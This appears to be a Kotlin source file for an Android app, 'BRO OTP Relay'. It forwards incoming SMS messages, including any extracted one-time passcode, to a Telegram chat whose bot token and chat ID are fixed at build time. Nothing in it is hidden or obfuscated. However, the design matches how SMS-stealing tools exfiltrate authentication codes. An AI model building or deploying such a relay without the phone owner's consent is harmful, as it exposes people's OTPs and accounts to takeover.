package com.brootp.app.network

import com.brootp.app.BuildConfig
import com.brootp.app.data.preferences.RelayPreferences
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.flow.first
import kotlinx.coroutines.withContext
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject
import java.util.concurrent.TimeUnit

data class GatewayStatus(
    val isConfigured: Boolean,
    val hasMigratedSupergroup: Boolean
)

sealed interface TelegramSendResult {
    data class Delivered(
        val telegramMessageId: Long,
        val migratedToSupergroup: Boolean
    ) : TelegramSendResult

    data class Failure(val reason: String) : TelegramSendResult
}

data class GatewayTestResult(
    val success: Boolean,
    val summary: String
)

class TelegramGatewayClient(
    private val preferences: RelayPreferences
) {
    private val client = OkHttpClient.Builder()
        .connectTimeout(15, TimeUnit.SECONDS)
        .readTimeout(20, TimeUnit.SECONDS)
        .writeTimeout(15, TimeUnit.SECONDS)
        .build()

    private val jsonMediaType = "application/json; charset=utf-8".toMediaType()

    fun isBuiltInGatewayConfigured(): Boolean {
        val token = BuildConfig.TELEGRAM_BOT_TOKEN.trim()
        val chatId = BuildConfig.TELEGRAM_CHAT_ID.trim()
        return token.isNotBlank() &&
            token != "UNCONFIGURED" &&
            chatId.isNotBlank() &&
            chatId != "UNCONFIGURED"
    }

    suspend fun getGatewayStatus(): GatewayStatus {
        val settings = preferences.settingsFlow.first()
        return GatewayStatus(
            isConfigured = isBuiltInGatewayConfigured(),
            hasMigratedSupergroup = !settings.migratedChatId.isNullOrBlank()
        )
    }

    suspend fun sendSmsRelayMessage(
        sender: String,
        simLabel: String,
        extractedOtp: String?,
        body: String
    ): TelegramSendResult = withContext(Dispatchers.IO) {
        if (!isBuiltInGatewayConfigured()) {
            return@withContext TelegramSendResult.Failure(
                "Built-in Telegram Gateway secrets are not configured in BuildConfig."
            )
        }

        val settings = preferences.settingsFlow.first()
        val initialChatId = settings.migratedChatId?.takeIf { it.isNotBlank() }
            ?: BuildConfig.TELEGRAM_CHAT_ID.trim()

        val htmlPayload = formatHtmlMessage(
            sender = sender,
            simLabel = simLabel,
            extractedOtp = extractedOtp,
            body = body
        )

        val firstAttempt = executeSendMessage(initialChatId, htmlPayload)
        if (firstAttempt.telegramMessageId != null) {
            return@withContext TelegramSendResult.Delivered(
                telegramMessageId = firstAttempt.telegramMessageId,
                migratedToSupergroup = false
            )
        }

        val migratedId = firstAttempt.migrateToChatId
        if (!migratedId.isNullOrBlank()) {
            preferences.setMigratedChatId(migratedId)
            val retryAttempt = executeSendMessage(migratedId, htmlPayload)
            if (retryAttempt.telegramMessageId != null) {
                return@withContext TelegramSendResult.Delivered(
                    telegramMessageId = retryAttempt.telegramMessageId,
                    migratedToSupergroup = true
                )
            }
            return@withContext TelegramSendResult.Failure(
                retryAttempt.errorDescription ?: "Supergroup retry failed."
            )
        }

        TelegramSendResult.Failure(
            firstAttempt.errorDescription ?: "Telegram delivery failed."
        )
    }

    suspend fun testGateway(): GatewayTestResult = withContext(Dispatchers.IO) {
        if (!isBuiltInGatewayConfigured()) {
            return@withContext GatewayTestResult(
                success = false,
                summary = "Gateway not configured at build time."
            )
        }

        val token = BuildConfig.TELEGRAM_BOT_TOKEN.trim()
        val settings = preferences.settingsFlow.first()
        val targetChatId = settings.migratedChatId?.takeIf { it.isNotBlank() }
            ?: BuildConfig.TELEGRAM_CHAT_ID.trim()

        return@withContext try {
            val getMeReq = Request.Builder()
                .url("https://api.telegram.org/bot$token/getMe")
                .get()
                .build()

            client.newCall(getMeReq).execute().use { response ->
                val raw = response.body?.string().orEmpty()
                val json = JSONObject(raw)
                if (!response.isSuccessful || !json.optBoolean("ok", false)) {
                    return@withContext GatewayTestResult(
                        success = false,
                        summary = json.optString("description", "Bot token verification failed.")
                    )
                }
            }

            val getChatBody = JSONObject()
                .put("chat_id", targetChatId)
                .toString()
                .toRequestBody(jsonMediaType)

            val getChatReq = Request.Builder()
                .url("https://api.telegram.org/bot$token/getChat")
                .post(getChatBody)
                .build()

            client.newCall(getChatReq).execute().use { chatResp ->
                val chatRaw = chatResp.body?.string().orEmpty()
                val chatJson = JSONObject(chatRaw)
                if (chatResp.isSuccessful && chatJson.optBoolean("ok", false)) {
                    val chatType = chatJson.optJSONObject("result")?.optString("type").orEmpty()
                    GatewayTestResult(
                        success = true,
                        summary = "Gateway reachable (${chatType.ifBlank { "chat" }} verified)."
                    )
                } else {
                    val migrated = extractMigrateChatId(chatJson)
                    if (!migrated.isNullOrBlank()) {
                        preferences.setMigratedChatId(migrated)
                        GatewayTestResult(
                            success = true,
                            summary = "Supergroup migration detected and cached automatically."
                        )
                    } else {
                        GatewayTestResult(
                            success = false,
                            summary = chatJson.optString("description", "Target chat unreachable.")
                        )
                    }
                }
            }
        } catch (ex: Exception) {
            GatewayTestResult(
                success = false,
                summary = ex.message ?: "Network error contacting Telegram."
            )
        }
    }

    private data class SendAttemptOutcome(
        val telegramMessageId: Long? = null,
        val migrateToChatId: String? = null,
        val errorDescription: String? = null
    )

    private fun executeSendMessage(chatId: String, htmlText: String): SendAttemptOutcome {
        val token = BuildConfig.TELEGRAM_BOT_TOKEN.trim()
        val payload = JSONObject()
            .put("chat_id", chatId)
            .put("text", htmlText)
            .put("parse_mode", "HTML")
            .put("disable_web_page_preview", true)

        val request = Request.Builder()
            .url("https://api.telegram.org/bot$token/sendMessage")
            .post(payload.toString().toRequestBody(jsonMediaType))
            .build()

        return try {
            client.newCall(request).execute().use { response ->
                val rawBody = response.body?.string().orEmpty()
                val json = runCatching { JSONObject(rawBody) }.getOrNull()
                if (response.isSuccessful && json?.optBoolean("ok", false) == true) {
                    val messageId = json.optJSONObject("result")?.optLong("message_id") ?: 0L
                    SendAttemptOutcome(telegramMessageId = messageId)
                } else {
                    val migratedId = json?.let(::extractMigrateChatId)
                    val description = json?.optString("description")
                        ?.takeIf { it.isNotBlank() }
                        ?: "HTTP ${response.code}"
                    SendAttemptOutcome(
                        migrateToChatId = migratedId,
                        errorDescription = description
                    )
                }
            }
        } catch (ex: Exception) {
            SendAttemptOutcome(errorDescription = ex.message ?: "Network error")
        }
    }

    private fun extractMigrateChatId(json: JSONObject): String? {
        val params = json.optJSONObject("parameters") ?: return null
        if (!params.has("migrate_to_chat_id")) return null
        val id = params.optLong("migrate_to_chat_id", 0L)
        return if (id != 0L) id.toString() else null
    }

    private fun formatHtmlMessage(
        sender: String,
        simLabel: String,
        extractedOtp: String?,
        body: String
    ): String {
        val escapedSender = escapeHtml(sender)
        val escapedSim = escapeHtml(simLabel)
        val escapedBody = escapeHtml(body)
        return buildString {
            append("<b>BRO OTP Relay</b>\n")
            append("<b>Sender:</b> <code>").append(escapedSender).append("</code>\n")
            append("<b>SIM:</b> ").append(escapedSim).append('\n')
            if (!extractedOtp.isNullOrBlank()) {
                append("<b>OTP Code:</b> <code>").append(escapeHtml(extractedOtp)).append("</code>\n")
            }
            append("\n").append(escapedBody)
        }
    }

    private fun escapeHtml(input: String): String {
        return input
            .replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace(">", "&gt;")
    }
}
